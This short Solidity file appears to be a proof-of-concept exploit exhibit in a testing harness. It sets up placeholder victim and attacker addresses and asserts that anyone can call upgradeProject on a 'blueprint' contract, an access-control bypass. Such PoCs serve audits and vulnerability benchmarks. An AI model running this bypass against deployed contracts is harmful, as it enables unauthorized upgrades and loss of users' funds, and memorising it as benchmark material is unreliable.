// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", address(0xCAFE), "https://server"
        );

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");
    }
}
